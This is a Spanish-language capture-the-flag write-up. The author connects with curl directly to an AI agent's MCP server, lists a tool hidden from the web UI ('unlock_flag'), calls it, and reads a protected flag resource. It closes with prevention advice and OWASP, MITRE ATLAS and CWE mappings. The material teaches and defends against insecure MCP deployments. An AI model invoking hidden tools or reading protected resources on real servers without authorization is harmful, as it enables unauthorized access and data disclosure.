# Level 7 - Master of Resources

![Interfaz del nivel: Level 7 Master of Resources. La UI web está caída, pero el servidor MCP subyacente sigue accesible por API](../assets/advanced-07-master-of-resources-01.png)

> Enlace de recursos de MCP. La interfaz principal no está disponible, pero el servidor de recursos subyacente sigue accesible para las llamadas a la API.

Agente: ¡Bienvenido! Alguien cortó mi conexión con el servidor MCP y necesito tu ayuda para conectarme. Esta es la dirección: [/level/7/mcp](https://ctf.arkx.ninja/level/7/mcp) . No puedo hacer mucho más.

### Herramientas
En el panel no figura ninguna tool (NO TOOLS!!): todo el juego pasa por hablarle directo al endpoint MCP.

Por el título del desafío (Master of Resources), intuyo que la cosa va por los `resources` del endpoint MCP.

## Reconocimiento
Primero pego directo al endpoint de MCP y me devuelve este error:
![Abrir el endpoint MCP en el navegador devuelve HTTP 406 Not Acceptable: el server MCP (transporte Streamable HTTP) rechaza el GET con `Accept: text/html`](../assets/advanced-07-master-of-resources-02.png)

Este error (**HTTP 406 Not Acceptable**) ocurre cuando un cliente HTTP envía una solicitud a un servidor **MCP (Model Context Protocol) con transporte Streamable HTTP** sin indicar en su encabezado `Accept` que admite flujos de eventos (_Server-Sent Events_ o SSE).

#### Causas comunes
- **Abrir la URL en el navegador:** Visitar el _endpoint_ directamente desde un navegador envía una petición `GET` con `Accept: text/html`, lo que provoca el rechazo inmediato.
- **Encabezados incompletos en `curl` o clientes API:** Enviar un `POST` únicamente con `Accept: application/json` (o sin el encabezado `Accept`) falla la validación del servidor.
- **Desajuste de transporte:** El cliente MCP está configurado para usar transporte HTTP simple o `stdio` contra un servidor que espera `streamable_http`.

Agregar el encabezado `Accept` y el metodo `POST` , tambien la cookie en este caso.
Ademas! En el protocolo **MCP (Model Context Protocol)**, el método `initialize` es el **apretón de manos (_handshake_) obligatorio** para iniciar una sesión antes de poder llamar a cualquier herramienta (`tools/call`) o leer recursos (`resources/read`).
```
curl -i -X POST "https://ctf.arkx.ninja/level/7/mcp" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json, text/event-stream" \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"redteam","version":"1.0"}}}'
```

- **`"protocolVersion": "2025-06-18"`**: Le indica al servidor qué versión de la especificación MCP habla tu cliente. El servidor la valida para confirmar que ambos entienden el mismo formato de mensajes y transportes (como _Streamable HTTP_).
- **`"capabilities": {}`**: Declara qué funciones opcionales soporta tu cliente (por ejemplo, `roots`, `sampling` o `elicitation`). Al enviarlo vacío (`{}`), le dices al servidor: _"Soy un cliente básico, solo necesito consultar tus herramientas/recursos sin funciones extra"_, lo cual es suficiente para interactuar con la mayoría de los servidores
- **`"clientInfo": {"name": "redteam", "version": "1.0"}`**: Es un metadato identificativo (similar a un _User-Agent_ en HTTP). El servidor lo exige por esquema JSON-RPC para registrar qué cliente se está conectando, aunque puedes poner el nombre y versión que quieras.

PERO! Obtengo un `302`, lo que significa que el servidor redirige la petición a la página principal porque no estoy autenticado.
![El handshake sin cookie devuelve un 302: el server redirige al login porque la request no está autenticada](../assets/advanced-07-master-of-resources-03.png)

Copio la cookie de sesión de la plataforma desde el navegador (DevTools > Network > el request al endpoint > header `Cookie`). Son los tokens de Cognito (`idToken`, `accessToken`, `refreshToken`, `sessionId`).
![La cookie de sesión en DevTools (valor censurado): son los tokens de Cognito de mi sesión autenticada en la plataforma](../assets/advanced-07-master-of-resources-04.png)

```
COOKIE="idToken=<TU_ID_TOKEN>; accessToken=<TU_ACCESS_TOKEN>; refreshToken=<TU_REFRESH_TOKEN>; sessionId=<TU_SESSION_ID>"
```

```
curl -i -X POST "https://ctf.arkx.ninja/level/7/mcp" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json, text/event-stream" \
  -b "$COOKIE" \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"redteam","version":"1.0"}}}'
```

Rehago la petición con la cookie (`-b "$COOKIE"`) y ahí sí completo el handshake: obtengo la `mcp-session-id`.
![El handshake con cookie devuelve HTTP/2 200 y el header `mcp-session-id`; el serverInfo dice que el MCP se llama "Weather" v1.26.0 y declara tools, resources y prompts](../assets/advanced-07-master-of-resources-05.png)

Obtuve un **`HTTP/2 200`** y complete el _handshake_ inicial con el servidor MCP. Los datos clave que devolvió son:
- **`mcp-session-id: 74da9d2864f5440bb50bad2ffaa6efaa`**: Este es el **ID de mi sesión MCP**. Es fundamental que guardarlo y enviarlo en todas las siguientes peticiones como encabezado (`-H "Mcp-Session-Id: 74da9d2864f5440bb50bad2ffaa6efaa"`).
- **Identidad del servidor (`serverInfo`)**: Se llama `"Weather"` (versión `1.26.0`).
- **Capacidades del servidor (`capabilities`)**: El servidor declara que tiene **herramientas (`tools`)**, **recursos (`resources`)** y **_prompts_ (`prompts`)** disponibles para consultarlos.

```
SID="74da9d2864f5440bb50bad2ffaa6efaa"
```

Con el SID en consola, vamos a listar las tools disponibles
```
curl -s -X POST "https://ctf.arkx.ninja/level/7/mcp" -H "Content-Type: application/json" -H "Accept: application/json, text/event-stream" -H "Mcp-Session-Id: $SID" -b "$COOKIE" -d '{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}' | sed -n 's/^data: //p' | jq .
```

Hay una sola tool, `unlock_flag`, con descripción "Unlocks the flag resource, allowing it to be accessed." y sin argumentos. Ojo: esta tool no estaba expuesta en la web.
![`tools/list` devuelve una única tool `unlock_flag`: "Unlocks the flag resource, allowing it to be accessed"](../assets/advanced-07-master-of-resources-06.png)

Para no escribir siempre la misma request creamos una funcion y la dejamos en consola
```
mcp() {
  curl -s -X POST "https://ctf.arkx.ninja/level/7/mcp" \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -H "Mcp-Session-Id: $SID" \
    -b "$COOKIE" \
    -d "$1" | sed -n 's/^data: //p' | jq .
}
```

Lo unico que cambiamos son los parametros que le pasamos. En este caso quiero ver los `resources` a los que tenemos acceso.
```
mcp '{"jsonrpc":"2.0","id":3,"method":"resources/list","params":{}}'
```
![`resources/list` devuelve 2 resources: `get_flag` (`resource://flag`) y `get_super_secret` (`resource://super-secret`, "Returns the super secret to the user")](../assets/advanced-07-master-of-resources-07.png)

Hay 2 `resources`:
- `get_flag` -> `resource://flag`
- `get_super_secret` -> `resource://super-secret`

DE MOMENTO TENGO:
1 tool llamada `unlock_flag` y 2 resources.

Pruebo leer el resource `get_flag` directamente (al fin y al cabo es lo que quiero):
```c
mcp '{ "jsonrpc": "2.0", "id": 4, "method": "resources/read", "params": { "uri": "resource://flag" }}'
```
![`resources/read` sobre `resource://flag` devuelve `flag is locked`: el recurso existe pero está "bloqueado"](../assets/advanced-07-master-of-resources-08.png)

Como era de esperar, `flag is locked`: el recurso existe pero está bloqueado.

## Exploit
La clave: la tool `unlock_flag` no estaba listada en la web, pero por MCP la puedo llamar igual. La invoco directo para desbloquear el recurso.
```c
mcp '{"jsonrpc":"2.0","id":8,"method":"tools/call","params":{"name":"unlock_flag","arguments":{}}}'
```
![`tools/call` sobre `unlock_flag` responde "Flag has been unlocked! You can now access the flag resource." (isError: false)](../assets/advanced-07-master-of-resources-09.png)

Con el recurso desbloqueado, vuelvo a leer `resource://flag`:
```c
mcp '{ "jsonrpc": "2.0", "id": 4, "method": "resources/read", "params": { "uri": "resource://flag" }}'
```
![Ahora `resources/read` sobre `resource://flag` devuelve la flag: "You did it! the flag is: flag-e729eb"](../assets/advanced-07-master-of-resources-10.png)

Flag: `flag-e729eb`. Nunca necesité la web ni el "agente": hablándole directo al servidor MCP pude listar y llamar una tool oculta (`unlock_flag`) y leer un recurso protegido. El "candado" de la flag era control de acceso puesto del lado equivocado.

### Lección aprendida: MCP Server Resource Security

_Nota: esta sección la provee la propia plataforma ARKX al completar el nivel; se reproduce aquí tal cual._

**Qué pasó:** El servidor MCP exponía recursos protegidos que los usuarios podían leer directamente, salteándose los controles de acceso que se suponía que había.

**Por qué es peligroso:** Los servidores MCP están diseñados para exponer recursos y tools a los usuarios. Si metés recursos protegidos o sensibles en un servidor MCP, los usuarios los pueden leer directo, sin importar los mecanismos de autenticación que implementes.

**Prevención:**

- Nunca incluir recursos protegidos en un servidor MCP: los usuarios los pueden leer.
- Exponer solo recursos públicos y no sensibles a través de servidores MCP.
- Mantener los datos sensibles y los recursos protegidos en backends con controles de acceso adecuados.
- Usar los servidores MCP solo para tooling y recursos públicos.
- Implementar una separación real entre los recursos del MCP y los recursos protegidos del backend.
- Asumir que todo lo expuesto a través de un servidor MCP es accesible para los usuarios.

**Lección clave:** Nunca incluyas recursos protegidos en un servidor MCP: los usuarios los pueden leer. Los servidores MCP están pensados para transparencia y acceso del usuario, así que cualquier recurso expuesto ahí debería considerarse público.

## Mapping

**OWASP Top 10 for LLM Applications (2025)**
- [LLM06:2025 Excessive Agency](https://genai.owasp.org/llmrisk/llm062025-excessive-agency/): el servidor MCP expone una tool privilegiada (`unlock_flag`) y recursos (`get_flag`, `get_super_secret`) accesibles directo por la API, sin ningún control de autorización real. La web escondía la tool, pero cualquier cliente autenticado la puede listar y llamar: el MCP da mucha más funcionalidad de la que debería.
- [LLM02:2025 Sensitive Information Disclosure](https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/): los recursos protegidos (la flag y un `get_super_secret`) viven adentro del servidor MCP y se leen con un simple `resources/read`. El dato sensible estaba del lado del MCP, que es justo el que el usuario puede consultar.

**MITRE ATLAS:**

| Rol | Técnica |
| --- | --- |
| Principal | [`AML.T0053` AI Agent Tool Invocation](https://atlas.mitre.org/techniques/AML.T0053) |
| Soporte (exfiltración) | [`AML.T0024` Exfiltration via AI Inference API](https://atlas.mitre.org/techniques/AML.T0024) |

Acá no hubo chat con el agente: le hablé directo al servidor MCP por HTTP. Invoqué su tool `unlock_flag` por el protocolo (`AML.T0053`) y leí el recurso protegido; el contenido (la flag) volvió dentro de la respuesta de la API MCP (`AML.T0024`).

**Clase técnica (CWE):** [CWE-862](https://cwe.mitre.org/data/definitions/862.html) (Missing Authorization): ni la tool `unlock_flag` ni el recurso de la flag hacían ningún chequeo de autorización; alcanzaba con estar autenticado para desbloquear y leer. Relacionada: [CWE-656](https://cwe.mitre.org/data/definitions/656.html) (Reliance on Security Through Obscurity): la única "protección" era que la web no listaba la tool, pero seguía siendo invocable por la API MCP.